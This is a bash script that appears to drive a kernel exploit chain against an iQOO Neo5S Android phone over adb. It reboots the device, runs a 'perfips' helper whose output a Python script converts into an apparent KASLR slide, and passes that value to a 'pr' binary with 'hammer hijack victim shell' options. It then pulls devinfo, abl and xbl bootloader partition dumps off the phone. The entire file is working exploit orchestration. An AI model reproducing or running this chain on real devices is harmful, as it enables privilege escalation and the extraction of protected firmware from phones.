#!/bin/bash
export MSYS_NO_PATHCONV=1
ADB="D:/Data/SDK/Android/platform-tools/adb.exe"
W="D:/Data/Work/Project/IQOO-Neo5S/ghostlock"
cd "$W" || exit 1
echo "=== reboot $(date) ==="
"$ADB" reboot
sleep 45
"$ADB" wait-for-device
for i in $(seq 1 60); do
  B=$("$ADB" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
  [ "$B" = "1" ] && { echo "booted iter=$i"; break; }
  sleep 3
done
for i in $(seq 1 45); do
  L=$("$ADB" shell cat /proc/loadavg 2>/dev/null | awk '{print int($1)}')
  echo "load iter $i = $L"
  if [ -n "$L" ] && [ "$L" -lt 8 ]; then echo "LOAD OK"; break; fi
  sleep 5
done
"$ADB" push build/perfips /data/local/tmp/perfips 2>&1
"$ADB" shell 'chmod 755 /data/local/tmp/perfips; rm -f /data/local/tmp/ips4.txt; /data/local/tmp/perfips 15 173 > /data/local/tmp/ips4.txt'
"$ADB" pull /data/local/tmp/ips4.txt "$W/ips4.txt" 2>&1 | tail -1
SLIDE=$(python "$W/slide_neo5s.py" "$W/ips4.txt" 2>&1 | tail -1)
echo "SLIDE_RESULT: $SLIDE"
S=$(echo "$SLIDE" | grep -oE 'SLIDE [0-9a-f]+' | awk '{print $2}')
echo "S=$S"
if [ -z "$S" ]; then echo "NO SLIDE, abort"; exit 2; fi
"$ADB" push build/prbin /data/local/tmp/pr 2>&1
"$ADB" push dump2.sh /data/local/tmp/dump2.sh 2>&1
"$ADB" shell "chmod 755 /data/local/tmp/pr /data/local/tmp/dump2.sh; rm -f /data/local/tmp/pr.log /data/local/tmp/dump2.log /data/local/tmp/devinfo_full.bin /data/local/tmp/abl_4m.img /data/local/tmp/xbl.img; date; /data/local/tmp/pr $S hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=/data/local/tmp/dump2.sh"
echo "PR RC=$?"
"$ADB" wait-for-device
sleep 5
"$ADB" shell 'cat /proc/uptime; echo "---dump2---"; cat /data/local/tmp/dump2.log 2>&1; echo "---tail---"; tail -12 /data/local/tmp/pr.log' 2>&1
"$ADB" pull /data/local/tmp/devinfo_full.bin "$W/devinfo_full.bin" 2>&1 | tail -1
"$ADB" pull /data/local/tmp/abl_4m.img "$W/abl_4m.img" 2>&1 | tail -1
"$ADB" pull /data/local/tmp/xbl.img "$W/xbl.img" 2>&1 | tail -1
echo "done $(date)"
